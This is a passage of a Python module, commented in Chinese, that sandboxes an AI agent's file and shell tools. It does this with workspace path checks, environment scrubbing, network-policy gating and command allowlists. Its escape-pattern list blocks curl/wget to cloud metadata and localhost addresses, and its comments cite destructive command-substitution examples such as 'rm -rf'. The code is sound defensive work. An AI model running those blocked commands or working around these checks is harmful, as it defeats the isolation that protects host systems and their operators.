"""sandbox — per-user 运行环境隔离（A 层：代码级 root/cwd 锁定）

所有 agent 文件/命令工具强制在 `SANDBOX_ROOT/{tenant}/{user}/workspace/` 内
执行，模型无法接触宿主文件系统（解决：思考/输出暴露服务器真实路径）。

- get_sandbox_dir() / workspace_dir()：由 contextvars（user/tenant）推导
- safe_join()：相对路径 clamp 到 workspace，拒绝 ../ 与绝对路径逃逸
"""

from __future__ import annotations

import logging
import os
import re
import shlex
import subprocess
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any

logger = logging.getLogger(__name__)

#: 沙箱根环境变量名（多副本部署必须指向共享卷；启动校验见 app.main.verify_sandbox_root）
SANDBOX_ROOT_ENV = "SANDBOX_ROOT"

#: 代理类环境变量：**永不从宿主继承**，只能由出口策略显式注入。
#:
#: 为什么不直接把它们列进 `sandboxed_env()` 的 allow 集合：那样宿主 shell 里
#: 一个 `HTTP_PROXY` 就会被原样带进沙箱子进程 —— 既让"禁网的会话"多出一条现成
#: 出口，也让行为随机器环境漂移（开发机有代理、CI 没有）。
#: 它们出现在这里，是因为 P1 的协作式出口代理要经由同一份子进程环境下发；
#: 在 P1 落地前这份名单只用于**剔除宿主值**。
_PROXY_ENV_KEYS: tuple[str, ...] = (
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "all_proxy",
    "NO_PROXY",
    "no_proxy",
)

#: Windows 下用 cmd /c 包裹执行前，拦截参数中的 shell 元字符
#: （这些字符经 shlex.split 保留后传给 cmd /c 会被解释为 shell 语法，绕过白名单）
_SHELL_META = re.compile(r"[|&;`$()<>#\n]")


def sandbox_root() -> Path:
    """沙箱根：默认置于进程 cwd 上两级（项目外），避免 workspace 路径
    泄露服务器项目结构（S 安全修复：cwd 泄露项目/python-engine 前缀）。

    注意：默认值是**进程本地路径**，仅适用于单机开发。多副本部署必须显式设置
    SANDBOX_ROOT 指向共享卷（NFS/PVC），否则同一用户的任务落到不同副本时
    看不到彼此写入的文件（agent 文件工作流"间歇性失忆"）。
    """
    env = os.environ.get(SANDBOX_ROOT_ENV)
    if env:
        return Path(env).resolve()
    # 无论 cwd 是项目根还是子目录（python-engine），上两级都到项目外
    return Path(os.getcwd()).resolve().parent.parent / "chiron-sandbox"


def get_sandbox_dir() -> Path:
    """当前 user 的沙箱根（由 context 推导，自动创建）。"""
    from app.tools.context import get_tenant_id, get_user_id

    tenant = get_tenant_id() or "default"
    user = get_user_id() or "anonymous"
    d = sandbox_root() / tenant / user
    try:
        d.mkdir(parents=True, exist_ok=True)
    except OSError as e:
        logger.warning("sandbox dir create failed: %s", e)
    return d


def project_root() -> Path | None:
    """当前会话绑定的项目根（= 用户选中的真实项目目录）。

    来源是 ``app/tools/context.py`` 的会话级上下文键 ``project_root``，由上层
    （Go 网关 / 回合启动）注入。**未设置或不可用时返回 ``None``**，调用方回退到
    沙箱 workspace —— 回退是刻意的：宁可让 agent 在沙箱里工作，也不要因为一个
    坏路径让所有工具直接报错。

    只接受**绝对路径且确实存在的目录**。相对路径会被解析成进程 cwd 下的子目录，
    那是"看起来能用其实指错地方"的典型故障，因此一律拒绝。
    """
    from app.tools.context import get_tool_context

    raw = get_tool_context("project_root")
    if not raw:
        return None
    try:
        candidate = Path(str(raw))
        if not candidate.is_absolute() or not candidate.is_dir():
            return None
        return candidate.resolve()
    except OSError:
        return None


def workspace_dir() -> Path:
    """agent 文件操作的唯一根目录（兼容别名）。

    真正解析在 :func:`active_workspace_root`：影子 > 真实项目根 > 沙箱 workspace。
    保留这个函数名是因为 ``safe_join`` / ``git_tools`` / ``run_code`` 等调用点很多，
    逐处改名只会制造无意义的 diff。
    """
    return active_workspace_root()


def sandbox_workspace() -> Path:
    """沙箱 scratch 根：画布/无项目会话与 ``.tmp`` 使用，**永远不是影子**。"""
    d = get_sandbox_dir() / "workspace"
    try:
        d.mkdir(parents=True, exist_ok=True)
    except OSError as e:
        logger.warning("workspace dir create failed: %s", e)
    return d


def effective_search_root() -> Path | None:
    """当前回合的**项目搜索/索引根**：影子 > 真实项目根 > None。

    与 :func:`active_workspace_root` 的唯一区别是**不返回沙箱 workspace**：
    没有绑定项目时不该为沙箱建 xerj 索引，prefix 注入也应保持为空。
    xerj 自动索引、prefix 派生与 ``grep_files`` 的 xerj 路由都必须用这一个根，
    否则编码模式在影子工作区里检索的还是真实仓库。
    """
    from app.tools.context import get_tool_context

    raw = get_tool_context("shadow_root")
    if raw:
        try:
            candidate = Path(str(raw))
            if candidate.is_absolute() and candidate.is_dir():
                return candidate
        except OSError:
            pass
    return project_root()


def active_workspace_root() -> Path:
    """本回合工具真正读写的根。

    优先级：

    1. ``shadow_root``（runtime 在创建影子后注入的会话上下文）；
    2. 真实项目根；
    3. 沙箱 workspace。

    注意 ``project_root()`` 仍然只回答“真实项目根”——检查点、审批票据、``@`` 引用
    归属需要它，不能因为 Agent 在影子里工作就改成影子路径。
    """
    root = effective_search_root()
    if root is not None:
        return root
    return sandbox_workspace()


def _sandbox_tmp_dir() -> Path:
    """沙箱子进程的 `TEMP`/`TMP`。

    **必须位于 workspace 之内**：`low_il` 子进程受 Windows no-write-up 约束，
    写不了 Medium 目录，而 `get_sandbox_dir()`（workspace 的父层）仍是 Medium ——
    实测在该目录建文件直接 `PermissionError(13)`。给 workspace 打 Low 标签的是
    `isolation._ensure_workspace_low_label()`，它只作用于 workspace 本身。

    git / ffmpeg / python 都会往 TEMP 写临时文件；TEMP 不可写会表现为"命令能启动、
    一写临时文件就失败"，报错离真正原因很远。
    """
    # **不能**用 ``workspace_dir() / ".tmp"``：切换项目根之后那会在**用户的仓库里**
    # 建一个 .tmp 目录 —— 既污染 git 状态，也可能被检查点当成未跟踪文件收进去。
    # 临时目录始终留在沙箱侧，与"agent 在哪里改代码"无关。
    d = get_sandbox_dir() / "workspace" / ".tmp"
    try:
        d.mkdir(parents=True, exist_ok=True)
    except OSError as e:  # noqa: BLE001 — 建不出来时退回沙箱 scratch，不阻断执行
        logger.warning("sandbox tmp dir create failed: %s", e)
        return sandbox_workspace()
    return d


def safe_join(rel: str) -> Path:
    """把路径解析到 workspace 内，拒绝逃逸。

    **语义是"必须在 workspace 之内"，不是"必须是相对路径"。** 早先这里一律拒绝
    Windows 驱动器前缀，于是模型/用户拿到工作区根之后传**根内的绝对路径**
    （`D:\\proj\\src\\a.py`）会被判成 `path escapes sandbox` —— 明明在圈内却报逃逸，
    表现就是"grep/read 工具被沙箱莫名拦住"，而文件其实完全可读。判据应当是
    **包含关系**（与 Reasonix 的 `within()` 同一个口径：`filepath.Rel` 后看有没有
    `..` 前缀），而不是路径的书写形态。

    绝对路径（驱动器前缀 / UNC）先按绝对路径解析，落在 base 内则放行，否则拒绝；
    相对路径仍走原来的 clamp。

    跨平台细节：`C:/Windows/win.ini` 在 **Linux** 上 `Path` 不认它是绝对路径
    （`C:` 不是驱动器），所以这里**显式**按驱动器形态判定并直接拒绝 —— 否则
    `(base / rel)` 会把它拼成一个无害但语义错的内层子目录，等于"看着拦了其实没拦"。
    这条也保证 Linux CI 上 `test_safe_join_rejects_escape` 与 Windows 行为一致。

    反斜杠同理：`..\\..\\..\\README.md` 在 Linux 上只是一个带反斜杠的**文件名**，
    `(base / raw)` 会老老实实落在圈内 —— 但调用方显然把它当路径发来。先把 `\\`
    统一成 `/` 再做包含判定，两种写法在任何平台都走同一套边界。
    """
    base = workspace_dir().resolve()
    raw = str(rel or "").replace("\\", "/")
    if re.match(r"^[A-Za-z]:[\\/]", raw) or raw.startswith(("\\\\", "//")):
        candidate = Path(raw)
        if not candidate.is_absolute():
            # Linux 上认不出的驱动器/UNC 形态：当作"圈外绝对路径"拒绝
            raise ValueError(f"path escapes sandbox: {rel}")
        target = candidate.resolve()
        raise_if_outside(base, target, rel)
        return target
    target = (base / raw).resolve()
    raise_if_outside(base, target, rel)
    return target


def raise_if_outside(base: Path, target: Path, shown: str) -> None:
    """包含关系判定：`target` 必须落在 `base` 之内，否则拒绝。

    用 `os.path.normcase` 折掉大小写/分隔符差异：Windows 上 `d:\\proj` 与 `D:\\proj`
    指向同一个目录，而纯字符串 `startswith` 会把它们判成两个 —— 于是"工作区根自己"
    也算逃逸。这正是"工具被沙箱莫名拦住"的第二个来源（第一个是拒绝绝对路径）。

    `os.path.commonpath` 而不是 `startswith(base)`：后者会把 `/work-evil` 当成
    `/work` 的子目录（Reasonix 的 `within()` 注释里点名过同一个坑）。
    """
    base_s = os.path.normcase(str(base))
    target_s = os.path.normcase(str(target))
    if base_s == target_s:
        return
    try:
        if os.path.commonpath([base_s, target_s]) == base_s:
            return
    except ValueError:
        # 不同驱动器 / 不同盘符前缀 ⇒ 必然在圈外
        pass
    raise ValueError(f"path escapes sandbox: {shown}")


def _egress_env_overrides() -> dict[str, str]:
    """把**出网策略**写进子进程环境（`isolation_network_policy`）。

    为什么必须注入：子进程里的 ``env_is_offline()``（``app/isolation_policy.py``）
    只读进程环境变量。父进程此前从不设置它，于是子进程恒读到"未设置" ⇒ 兜底判定
    永远落到 "undetermined" 分支，"已禁网"在进程层面是一个空承诺。

    取值优先级（三层，逐层回退）：

    1. 本回合的工具上下文（引擎父进程的正常路径，Go 网关注入的生效值）；
    2. 当前进程已有的同名环境变量 —— 这是**子进程再起子进程**的情形：
       沙箱 worker 里没有工具上下文，若直接用默认值覆盖，父进程注入的
       ``offline`` 会被悄悄降级成 ``default``，禁网在第二层就失效；
    3. 都没有 ⇒ ``default``（与历史行为一致，不吓到没开禁网的会话）。

    只有策略读取**抛异常**时才 fail-closed 写 ``offline`` —— 与
    ``fail_closed_network_denial`` 的约定一致：判定不可用不等于用户允许联网。
    """
    from app.isolation_policy import NETWORK_ENV_KEY, NetworkPolicy, policy_from_context

    # 延迟导入：`app.tools.context` 会在导入期拉起工具包，本模块是更底层的依赖。
    from app.tools.context import get_tool_context

    raw = get_tool_context("isolation")
    if isinstance(raw, dict):
        try:
            return {NETWORK_ENV_KEY: policy_from_context().network.value}
        except Exception as exc:  # noqa: BLE001 — 见 docstring：判定崩溃即 fail-closed
            logger.warning("sandboxed_env: isolation policy unreadable, failing closed: %s", exc)
            return {NETWORK_ENV_KEY: NetworkPolicy.OFFLINE.value}
    inherited = os.environ.get(NETWORK_ENV_KEY, "").strip()
    return {NETWORK_ENV_KEY: inherited or NetworkPolicy.DEFAULT.value}


def sandboxed_env() -> dict[str, str]:
    """执行环境：清理敏感/宿主变量，仅保留基础 PATH，并把用户目录变量
    重定向到沙箱内，防止 `$HOME`/`~` 泄漏宿主路径（S 安全修复）。

    注意：PYTHONPATH 和 PYTHONHOME 被显式排除（不在 allow 集合中），
    防止沙箱子进程通过 import 加载宿主模块。
    """
    allow = {
        "PATH",
        "SYSTEMROOT",
        "WINDIR",
        "COMSPEC",
        "TEMP",
        "TMP",
        "HOME",
        "USERPROFILE",
    }
    env = {k: v for k, v in os.environ.items() if k in allow}
    # 显式清除 PYTHONPATH/PYTHONHOME，防止沙箱子进程加载宿主模块
    env.pop("PYTHONPATH", None)
    env.pop("PYTHONHOME", None)
    env.pop("PYTHONSTARTUP", None)
    # 代理变量**不从宿主继承**：它们不在 allow 集合里，这里再显式剔除一次，
    # 是为了让"宿主有代理"和"宿主没有"跑出同一条路径（见 `_PROXY_ENV_KEYS`）。
    # P1 的协作式出口代理会在这一层之上注入，而不是让宿主值漏进来。
    for key in _PROXY_ENV_KEYS:
        env.pop(key, None)
    # 出网策略必须下发：子进程里的 `env_is_offline()` 只读环境变量，
    # 不注入就等于"禁网"只管得住父进程里的工具名（见 `_egress_env_overrides`）。
    env.update(_egress_env_overrides())
    # EG-1：仅在 `network=offline` 且处于 `run_in_sandbox` 的协作式代理会话中注入
    # 带一次性 token 的代理变量；default 档、或无会话的直接调用恒为空字典。
    from app.tools.egress import egress_env_overrides

    env.update(egress_env_overrides())
    env["HOME"] = str(workspace_dir())
    env["USERPROFILE"] = str(workspace_dir())
    # TEMP/TMP 必须落在 **workspace 内部**，不能用 `get_sandbox_dir()`。
    #
    # Windows 的完整性检查是 no-write-up：`low_il` 子进程写不了 Medium 目录。
    # `_ensure_workspace_low_label()` 只给 workspace 本身打 Low 标签，它的**父层**
    # （`get_sandbox_dir()`）仍是 Medium —— 实测 low_il 子进程在该目录建文件直接
    # PermissionError(13)。而 git / ffmpeg / python 都会往 TEMP 写临时文件，
    # 于是"命令能启动、一写临时文件就失败"，报错还离真正原因很远。
    env["TEMP"] = str(_sandbox_tmp_dir())
    env["TMP"] = str(_sandbox_tmp_dir())
    # 沙箱子进程只跑模型代码（`run_code` 的 worker / 插件命令 / 钩子命令），**不需要**工具
    # 注册表 ⇒ 短路 `app/tools/__init__.py` 的 35 个 eager import。否则以
    # `python -m app.tools._sandbox_worker` 启动时会先把整条引擎依赖链拉进这个被清空的
    # env（其中 `logfire` 在 import 期调 `Path.home()`，缺 HOME 即 RuntimeError）。
    env["CHIRON_TOOLS_SKIP_REGISTRY"] = "1"
    return env


# ── 隔离档位：把命令变成真正会降级的 argv ──────────────────────────


def isolation_exec_argv(command: list[str]) -> list[str]:
    """按**当前生效的隔离档位**包装命令，使其真正按该档执行。

    这是 `shell_exec` / `persistent_shell` / 后台命令 / `git_*` / ffmpeg 共用的
    入口。为什么必须有这一层：Windows 的完整性级别只能改**当前进程**的令牌，
    且没有撤销 API —— 父进程一旦调用，被降级的是引擎自己。所以降级只能发生在
    真正执行命令的子进程里，父进程负责把它请起来并带上档位。

    此前各工具都是直接把命令交给 `create_subprocess_exec`，而父侧唯一的档位判据
    （`wrap_async_process`）只判 `rank < Level.JOB`，于是 `job` / `low_il` /
    `appcontainer` 三档的执行措施完全相同：切档位只是改了个显示值。实测已确认
    `low_il` 包装后子进程完整性从 Medium(0x2000) 降到 Low(0x1000)。

    异常**不外理**：调用方拿到异常应拒绝执行（fail-closed），不能退回无隔离路径。
    """
    from app.isolation import child_launch_argv, resolve_level

    return child_launch_argv(resolve_level(), command)


# 被禁止的 shell 逃逸模式（S 安全修复：cwd 锁定无法阻止命令内绝对路径访问宿主）
# 注意：生产部署为 Linux/alpine（见 Dockerfile），必须覆盖 Unix 绝对路径。
_ESCAPE_PATTERNS = [
    r"[A-Za-z]:[\\/]",  # Windows 盘符绝对路径 (C:\ 或 C:/)
    r"\\\\",  # UNC 路径
    r"(^|[^A-Za-z0-9_.])(\.\.)[\\/]",  # 父目录跳转 ..\ 或 ../
    r"\bcd\b[^&|;]*[A-Za-z]:[\\/]",  # cd 到绝对路径
    # Unix/Linux 逃逸：绝对路径（/xxx，2+ 字符路径段或单独 /）、~ 家目录、$HOME 变量。
    # 以空格/引号/分号开头界定，避免误伤相对路径（a/b）、URL（http://）
    # 与 Windows cmd 单字符开关（/b /d /s）。
    r"(?:^|[\s\"';])(?:/(?:[A-Za-z0-9_.-]{2,}|$)|~/?|\$\{?HOME\}?\b)",
    # 云元数据 / 内网地址（curl/wget 等 SSRF 常见目标）
    r"(?:^|[\s\"';])(?:curl|wget)\s+https?://(?:169\.254\.169\.254|127\.0\.0\.1|localhost)",
    # 命令替换：`_iter_executables` 只取每段**首个**可执行名，故 `echo $(rm -rf x)`
    # 的首词是 echo、能穿过白名单，而 shell 会真正执行 $() 内的命令。
    r"\$\(",
    r"`",
    # 换行：`_split_segments` 只按 `|` / `;` / `&&` / `||` 分段，**不按换行**，故
    # `echo ok\nrm -rf x` 会被当成一条命令、首词仍是 echo。
    r"[\r\n]",
]

# 允许在沙箱内执行的命令白名单（仅允许安全的 Python/数据操作命令）
_ALLOWED_EXECUTABLES: set[str] = {
    # Python 解释器
    "python",
    "python3",
    # Git 版本控制（经 _ensure_sandbox_repo 校验，不会穿透宿主仓库）
    "git",
    # 安全的基础命令
    "echo",
    "ls",
    "dir",
    "cat",
    "type",
    "head",
    "tail",
    "wc",
    "find",
    "grep",
    "sort",
    "uniq",
    "cut",
    "tr",
    "tee",
}

#: **受控开发命令**：在绑定项目 / 影子工作区里允许"装依赖 + 跑测试 + 构建"的最小集合。
#:
#: 为什么必须单独一张表而不是塞进 `_ALLOWED_EXECUTABLES`：那张表在**没有项目**的
#: 沙箱会话里也生效，把它当通用放行就等于给了一条无归属的"下载 + 执行任意包"通道。
#: 这里多一道 `_dev_commands_enabled()`：只有存在真实工作根（绑定项目或影子）才放行。
#:
#: 影子模式的闭环缺的就是这一层：`node_modules` / `.venv` 不复制进影子，Agent 想装
#: 依赖或跑测试却被命令白名单直接拒绝 —— "按需安装"只存在于设计里。
_DEV_EXECUTABLES: frozenset[str] = frozenset(
    {
        # JS/TS
        "npm",
        "npx",
        "pnpm",
        "yarn",
        "bun",
        "node",
        "tsc",
        # Python
        "pip",
        "pip3",
        "pytest",
        "uv",
        "poetry",
        "tox",
        "nox",
        # Rust / Go / 通用构建
        "cargo",
        "rustc",
        "go",
        "make",
        "cmake",
        "mvn",
        "gradle",
    }
)

#: 受控开发工具链 + Python 解释器：**带路径形态的可执行文件**只有这些名字允许按
#: 解析后路径（必须落在 workspace 内）放行；普通只读命令的绝对路径仍按逃逸拒绝。
_WORKSPACE_TOOLCHAIN_EXECUTABLES: frozenset[str] = _DEV_EXECUTABLES | frozenset(
    {"python", "python3"}
)

#: 这些子命令**必须联网**（装包/查索引/发布）。`network=offline` 下拒绝，
#: `default` 下放行 —— 这是"策略级"而不是"防火墙"，文案口径见 isolation_policy。
_DEV_NETWORK_SUBCOMMANDS: dict[str, frozenset[str]] = {
    "npm": frozenset(
        {
            "install",
            "i",
            "add",
            "ci",
            "update",
            "upgrade",
            "up",
            "dedupe",
            "publish",
            "dlx",
            "exec",
            "create",
            "init",
            "link",
            "view",
            "search",
            "outdated",
            "audit",
        }
    ),
    "pnpm": frozenset(
        {
            "install",
            "i",
            "add",
            "update",
            "up",
            "upgrade",
            "dlx",
            "create",
            "publish",
            "import",
            "outdated",
            "audit",
            "fetch",
        }
    ),
    "yarn": frozenset(
        {"install", "add", "upgrade", "up", "dlx", "create", "publish", "import", "outdated", "audit"}
    ),
    "bun": frozenset({"install", "i", "add", "update", "create", "publish", "x"}),
    # npx 的唯一用途就是"下载并执行一个包"，没有离线形态
    "npx": frozenset(),
    "pip": frozenset({"install", "download", "wheel"}),
    "pip3": frozenset({"install", "download", "wheel"}),
    "uv": frozenset({"add", "sync", "lock", "pip", "tool", "run"}),
    "poetry": frozenset({"add", "install", "update", "lock", "publish"}),
    "cargo": frozenset({"fetch", "install", "add", "update", "publish", "vendor", "search", "login"}),
    "go": frozenset({"get", "install"}),
    "mvn": frozenset({"dependency:resolve", "install", "deploy"}),
    "gradle": frozenset({"dependencies"}),
}

#: 允许在离线状态下仍执行的"本地缓存"开关：带它就说明命令自己承诺不联网。
_OFFLINE_FRIENDLY_FLAGS: frozenset[str] = frozenset(
    {"--no-index", "--offline", "--frozen-lockfile", "--prefer-offline", "--fetch", "--no-remote"}
)

#: `python -m <module>` 里**允许**的开发模块：构建/测试的实际入口。
#:
#: 其余模块仍按原口径拒绝 —— `-m` 的模块源码不在工作区，静态检查看不到，
#: 放行任意模块等于给了一条"用标准库/已装包执行任意代码"的通道。
_PYTHON_DEV_MODULES: frozenset[str] = frozenset(
    {
        "pytest",
        "unittest",
        "tox",
        "nox",
        "pip",
        "pip3",
        "uv",
        "poetry",
        "build",
        "venv",
        "compileall",
    }
)

#: `python -m <module>` 里会联网的模块 → 对应的可执行名（复用同一张子命令表）。
_DEV_MODULE_NETWORK_NAMES: dict[str, str] = {
    "pip": "pip",
    "pip3": "pip3",
    "uv": "uv",
    "poetry": "poetry",
}


def _dev_commands_enabled() -> bool:
    """受控开发命令是否可用：必须存在一个真实工作根（项目或影子）。

    纯沙箱 workspace 会话（画布 / 无项目）里不开放：那里的"项目声明"无从谈起，
    放行包管理器等于给出一对无归属的下载+执行能力。
    """
    from app.tools.context import get_tool_context

    if str(get_tool_context("shadow_root") or "").strip():
        return True
    return project_root() is not None


def _exe_allowed(exe_name: str, *, builtins: bool = False) -> bool:
    """可执行名是否允许。

    ``builtins`` 只对**文本**准入路径为真：``cd`` / ``export`` 这类没有独立可执行文件，
    直执（``create_subprocess_exec``）交给它们只会得到 WinError 2 / ENOENT，
    所以直执路径仍只认真正的可执行文件。
    """
    if exe_name in _ALLOWED_EXECUTABLES:
        return True
    if builtins and exe_name in _SHELL_BUILTINS:
        return True
    return exe_name in _DEV_EXECUTABLES and _dev_commands_enabled()


def _controlled_executable(token: str) -> tuple[str, str | None, bool, str | None]:
    """解析可执行文件名与路径形态（返回 ``(exe_name, resolved, is_path, reason)``）。

    带路径分隔符的可执行文件必须 resolve 到 workspace 内且确实存在；调用方还要用
    ``_WORKSPACE_TOOLCHAIN_EXECUTABLES`` 限制允许的受控工具链名字。裸名字保持原样，
    由 PATH 查找（不按 workspace 解析）。失败返回原因，调用方 fail-closed。
    """
    if "/" not in token and "\\" not in token:
        return _normalize_exe(token), None, False, None
    try:
        target = safe_join(token)
    except (ValueError, OSError) as exc:
        return "", None, True, f"executable escapes workspace: {exc}"
    if not target.is_file():
        return "", None, True, f"executable not found in workspace: {token}"
    return _normalize_exe(target.name), str(target), True, None


def offline_dev_reason(exe_name: str, args: list[str]) -> str | None:
    """``network=offline`` 下拦掉"必须联网"的开发子命令；``None`` = 放行。"""
    if exe_name not in _DEV_EXECUTABLES:
        return None
    try:
        from app.isolation_policy import policy_from_context

        policy = policy_from_context()
    except Exception:  # noqa: BLE001 — 策略层异常不阻断本地构建/测试
        return None
    if not policy.offline:
        return None
    if exe_name in {"npx"}:
        return (
            "isolation_network_denied: `npx` downloads and executes packages from the "
            f"registry, which needs network; session network policy is {policy.network.value} "
            f"(source={policy.source_network})"
        )
    blocked = _DEV_NETWORK_SUBCOMMANDS.get(exe_name)
    if not blocked:
        return None
    if any(arg in _OFFLINE_FRIENDLY_FLAGS for arg in args):
        return None
    subcommand = next((arg for arg in args if arg and not arg.startswith("-")), "")
    if subcommand.lower() not in blocked:
        return None
    return (
        f"isolation_network_denied: `{exe_name} {subcommand}` needs the package registry, "
        f"which session network policy {policy.network.value} forbids "
        f"(source={policy.source_network}); 用本地缓存（如 --no-index / --offline）"
        "或把该会话的网络策略改成 default"
    )


def offline_module_reason(module: str, argv: tuple[str, ...]) -> str | None:
    """`python -m <module>` 形态的联网闸门；``None`` = 放行。

    为什么需要：``python -m pytest`` / ``python -m pip install`` 是最常见的两种写法，
    而它们**不经过** :func:`offline_dev_reason` 的可执行名判定（可执行文件是 python）。
    不补这一层，`offline` 下 `python -m pip install x` 会整条漏过去。
    """
    top = (module or "").split(".")[0]
    exe = _DEV_MODULE_NETWORK_NAMES.get(top)
    if not exe:
        return None
    return offline_dev_reason(exe, _module_tail(list(argv), module))


def _module_tail(args: list[str], module: str) -> list[str]:
    """取出 `-m <module>` 之后的参数（兼容 `-mpytest` 紧贴写法）。"""
    for index, arg in enumerate(args):
        if arg == module or arg.endswith(f"-m{module}") or arg == f"-m{module}":
            return args[index + 1 :]
    return []


#: shell **内建**命令：没有独立可执行文件，因此不在 `_ALLOWED_EXECUTABLES` 里，
#: 但持久 shell 的既有用法依赖它们（`cd` 切目录、`exit` 设置退出码、`export` 环境变量…）。
#: S5-1 的教训：直接套用 shell_exec 的白名单会把这些能力一起砍掉（实测打挂 3 个既有测试）。
_SHELL_BUILTINS: frozenset[str] = frozenset(
    {
        "cd",
        "exit",
        "export",
        "unset",
        "set",
        "pwd",
        "alias",
        "unalias",
        "source",
        ".",
        "true",
        "false",
        "test",
        "read",
        "shift",
        "return",
        "wait",
    }
)

#: Windows cmd 内建命令的 `/x` 开关：会被路径检查误判成盘根逃逸（`exit /b 7` 的
#: `/b` 经 safe_join 变成 `\b`），而在 cmd 里它们是开关不是路径。只认这几个已知
#: 开关 —— `cd /c` 这类实为盘根的 token 仍按路径拒绝。
_WIN_BUILTIN_SWITCHES: frozenset[str] = frozenset({"/b", "/d", "/a", "/p"})

#: 命令**文本**准入用的白名单（`check_command_text` 专用）= 可执行白名单 ∪ shell 内建。
#: 保留它只为兼容既有引用；实际判定已收敛到 :func:`_exe_allowed`（多一层"受控开发命令"）。
_TEXT_ALLOWED: frozenset[str] = frozenset(_ALLOWED_EXECUTABLES) | _SHELL_BUILTINS


def _normalize_exe(name: str) -> str:
    """规范化可执行文件名：取 basename，去平台后缀，小写。"""
    name = Path(name).name.lower()
    for suffix in (".exe", ".cmd", ".bat", ".com"):
        if name.endswith(suffix):
            name = name[: -len(suffix)]
            break
    return name


@dataclass(frozen=True)
class ShellCommand:
    argv: tuple[str, ...] = ()
    assignments: tuple[str, ...] = ()
    redirections: tuple[tuple[str, str], ...] = ()


@dataclass(frozen=True)
class ShellProgram:
    commands: tuple[ShellCommand, ...] = ()
    operators: tuple[str, ...] = ()
    grouped: bool = False
    asynchronous: bool = False


@dataclass(frozen=True)
class _ShellToken:
    kind: str
    raw: str


_POSIX_OPERATORS = ("&>>", "<<<", "&&", "||", ">>", "<<", ">&", "<&", "<>", ">|", "&>", ";", "&", "|", "<", ">", "(", ")")
_CMD_OPERATORS = ("&&", "||", ">>", ">&", "<&", ">", "<", "&", "|", ";", "(", ")")
_RESERVED_WORDS = frozenset(
    {"if", "then", "elif", "else", "fi", "for", "while", "until", "do", "done", "case", "esac", "function", "select", "time", "coproc", "!"}
)
_ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_DANGEROUS_ENV_NAMES = frozenset(
    {
        "PATH", "PATHEXT", "HOME", "USERPROFILE", "CDPATH", "COMSPEC", "SYSTEMROOT", "WINDIR",
        "ENV", "BASH_ENV", "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP", "PYTHONINSPECT",
        "PYTHONWARNINGS", "PYTHONBREAKPOINT", "PYTHONUSERBASE",
    }
)


def _lex_shell(command: str, dialect: str) -> list[_ShellToken]:
    operators = _CMD_OPERATORS if dialect == "cmd" else _POSIX_OPERATORS
    tokens: list[_ShellToken] = []
    buf: list[str] = []
    quote = ""
    index = 0

    def flush() -> None:
        if buf:
            tokens.append(_ShellToken("word", "".join(buf)))
            buf.clear()

    while index < len(command):
        char = command[index]
        if dialect == "posix" and char == "\\":
            if index + 1 >= len(command):
                raise ValueError("trailing escape")
            buf.extend((char, command[index + 1]))
            index += 2
            continue
        if dialect == "posix" and char in ("'", '"'):
            buf.append(char)
            if not quote:
                quote = char
            elif quote == char:
                quote = ""
            index += 1
            continue
        if dialect == "cmd" and char == '"':
            buf.append(char)
            quote = "" if quote else '"'
            index += 1
            continue
        if not quote and char.isspace():
            flush()
            if dialect == "posix" and char in "\r\n":
                tokens.append(_ShellToken("op", ";"))
            index += 1
            continue
        if not quote and char == "#" and not buf:
            break
        operator = next((op for op in operators if command.startswith(op, index)), None)
        if operator and not quote:
            flush()
            tokens.append(_ShellToken("op", operator))
            index += len(operator)
            continue
        buf.append(char)
        index += 1
    if quote:
        raise ValueError("unterminated quote")
    flush()
    return tokens


def _word_value(raw: str, dialect: str) -> str:
    if dialect == "cmd":
        if "!" in raw:
            raise ValueError("delayed environment expansion is not inspectable")
        if "%" in raw and raw != "%CD%":
            raise ValueError("environment expansion is not inspectable")
        return raw.replace('"', "")
    quote = ""
    index = 0
    while index < len(raw):
        char = raw[index]
        if char == "\\":
            index += 2
            continue
        if char in ("'", '"'):
            if not quote:
                quote = char
            elif quote == char:
                quote = ""
        elif char == "$" and quote != "'":
            raise ValueError("parameter expansion is not inspectable")
        index += 1
    try:
        parts = shlex.split(raw, posix=True)
    except ValueError as exc:
        raise ValueError(f"invalid word: {exc}") from exc
    if len(parts) != 1:
        raise ValueError("invalid shell word")
    return parts[0]


class _ShellParser:
    def __init__(self, tokens: list[_ShellToken], dialect: str) -> None:
        self.tokens = tokens
        self.dialect = dialect
        self.index = 0
        self.operators: list[str] = []
        self.grouped = False
        self.asynchronous = False

    def parse(self) -> ShellProgram:
        commands = self._list(set())
        if self._peek() is not None:
            raise ValueError(f"unexpected token: {self._peek()}")
        if not commands:
            raise ValueError("empty command")
        return ShellProgram(tuple(commands), tuple(self.operators), self.grouped, self.asynchronous)

    def _peek(self) -> str | None:
        return self.tokens[self.index].raw if self.index < len(self.tokens) else None

    def _take(self) -> _ShellToken:
        token = self.tokens[self.index]
        self.index += 1
        return token

    def _list(self, stops: set[str]) -> list[ShellCommand]:
        commands: list[ShellCommand] = []
        while self._peek() not in stops and self._peek() is not None:
            if self._peek() == ";":
                if not commands:
                    raise ValueError("leading command separator")
                self._take()
                if self._peek() == ";":
                    raise ValueError("consecutive command separators")
                continue
            commands.extend(self._and_or())
            if self._peek() == ";":
                self._take()
                if self._peek() == ";":
                    raise ValueError("consecutive command separators")
                continue
            if self._peek() == "&":
                self._take()
                self.operators.append("&")
                self.asynchronous = True
                if self._peek() in {";", "&"}:
                    raise ValueError("invalid background command separator")
                continue
            break
        return commands

    def _and_or(self) -> list[ShellCommand]:
        commands = self._pipeline()
        while self._peek() in {"&&", "||"}:
            self.operators.append(self._take().raw)
            commands.extend(self._pipeline())
        return commands

    def _pipeline(self) -> list[ShellCommand]:
        commands = self._simple()
        while self._peek() == "|":
            self.operators.append(self._take().raw)
            commands.extend(self._simple())
        return commands

    def _simple(self) -> list[ShellCommand]:
        if self._peek() == "(":
            self._take()
            self.grouped = True
            commands = self._list({")"})
            if self._peek() != ")" or not commands:
                raise ValueError("unclosed or empty subshell")
            self._take()
            return commands
        if self._peek() == "{":
            self._take()
            self.grouped = True
            commands = self._list({"}"})
            if self._peek() != "}" or not commands:
                raise ValueError("unclosed or empty command group")
            self._take()
            return commands
        argv: list[str] = []
        assignments: list[str] = []
        redirections: list[tuple[str, str]] = []
        while self._peek() is not None:
            token = self._take()
            if token.kind == "op":
                if token.raw in {")", "}"}:
